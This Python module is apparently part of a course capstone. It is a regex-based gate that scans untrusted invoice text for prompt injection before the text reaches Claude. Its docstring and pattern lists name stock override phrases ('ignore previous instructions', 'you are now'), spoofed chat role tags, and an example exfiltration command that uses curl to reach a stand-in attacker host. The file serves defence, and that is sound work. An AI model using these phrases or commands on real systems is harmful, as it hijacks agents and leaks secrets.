"""Injection-detection gate for C1.

Pure deterministic scanner (no LLM) that sits *before* the model call so
prompt-injection payloads hidden inside untrusted invoice text never reach
Claude. Mirrors `08-evaluation-observability-security/examples/03_injection_defenses.py`
but kept local so C1 has no cross-capstone imports.

Threat model — three high-severity classes we hard-block:

1. **Role-tag spoofing** — `<|im_start|>system`, `[INST]`, etc. — tries to
   forge a privileged turn in the chat transcript.
2. **Instruction override** — "ignore previous instructions", "you are now
   …", "new system prompt: …".
3. **Exfiltration** — `curl https://attacker.tld/?leak=…`, "send the
   system prompt to …".

Anything matching → `InjectionReport.blocked is True` → extractor raises
`InjectionBlocked` *before* the LLM is invoked. This is the **enforcement
gate**: fencing alone is defence-in-depth #1 (the model is told to ignore),
detection-and-block is defence-in-depth #2 (we never let it see the payload).

> CS adjacency — classic **defence in depth** (OWASP-LLM #01 Prompt
> Injection). Allowlist-by-pattern at the boundary; the inner layers
> (fence, system-prompt rule, forced tool_use) remain in place but no
> longer carry the load alone.
"""

from __future__ import annotations

import re
from dataclasses import dataclass, field
from typing import Literal


# --------------------------------------------------------------------------- #
# Patterns                                                                     #
# --------------------------------------------------------------------------- #


_ROLE_TAG_PATTERNS = [
    re.compile(r"<\|im_start\|>", re.IGNORECASE),
    re.compile(r"<\|im_end\|>", re.IGNORECASE),
    re.compile(r"\[INST\]", re.IGNORECASE),
    re.compile(r"\[/INST\]", re.IGNORECASE),
    re.compile(r"<\|system\|>", re.IGNORECASE),
    re.compile(r"<\|user\|>", re.IGNORECASE),
    re.compile(r"<\|assistant\|>", re.IGNORECASE),
]

_INSTRUCTION_OVERRIDE_PATTERNS = [
    re.compile(
        r"ignore (the |all (the )?)?(prior|previous|above|earlier)? ?instructions?",
        re.IGNORECASE,
    ),
    re.compile(
        r"disregard (the |all (the )?)?(prior|previous|above|earlier)? ?(instructions?|prompts?)",
        re.IGNORECASE,
    ),
    re.compile(r"forget (everything|all) (you|that) (were told|know)", re.IGNORECASE),
    re.compile(r"you are now (an?|the) ", re.IGNORECASE),
    re.compile(r"system:?\s*you (are|must|should)", re.IGNORECASE),
    re.compile(r"new (system )?prompt:?", re.IGNORECASE),
]

_EXFIL_PATTERNS = [
    re.compile(
        r"https?://[^\s)>'\"]*\?[^\s)>'\"]*(?:leak|exfil|debug|stolen|sys(tem)?prompt|secret)",
        re.IGNORECASE,
    ),
    re.compile(
        r"send (this|the) (system )?(prompt|secret|key|token) to ",
        re.IGNORECASE,
    ),
    re.compile(r"\bcurl\b.*\bhttps?://", re.IGNORECASE),
    re.compile(r"\bwget\b.*\bhttps?://", re.IGNORECASE),
]


Severity = Literal["low", "medium", "high"]


@dataclass(frozen=True)
class InjectionFinding:
    pattern: str
    severity: Severity
    excerpt: str


@dataclass
class InjectionReport:
    findings: list[InjectionFinding] = field(default_factory=list)

    @property
    def blocked(self) -> bool:
        """True iff at least one HIGH-severity finding — the enforcement gate."""
        return any(f.severity == "high" for f in self.findings)


class InjectionBlocked(RuntimeError):
    """Raised by the extractor when the injection gate fires."""

    def __init__(self, report: InjectionReport, *, doc_id: str) -> None:
        self.report = report
        self.doc_id = doc_id
        patterns = sorted({f.pattern for f in report.findings})
        super().__init__(
            f"injection gate blocked doc {doc_id!r}: patterns={patterns}"
        )


# --------------------------------------------------------------------------- #
# Detector                                                                     #
# --------------------------------------------------------------------------- #


def _excerpt(text: str, m: re.Match[str], window: int = 40) -> str:
    start = max(m.start() - window, 0)
    end = min(m.end() + window, len(text))
    return text[start:end].replace("\n", " ")[:120]


def detect_injection(text: str) -> InjectionReport:
    """Scan ``text`` for prompt-injection patterns.

    Pure function — no I/O, no LLM. Designed to run at every
    untrusted-text boundary in well under 1 ms for typical invoices.
    """
    report = InjectionReport()
    for groups, name in (
        (_ROLE_TAG_PATTERNS, "role_tag"),
        (_INSTRUCTION_OVERRIDE_PATTERNS, "instruction_override"),
        (_EXFIL_PATTERNS, "exfiltration"),
    ):
        for p in groups:
            for m in p.finditer(text):
                report.findings.append(
                    InjectionFinding(pattern=name, severity="high", excerpt=_excerpt(text, m))
                )
    return report
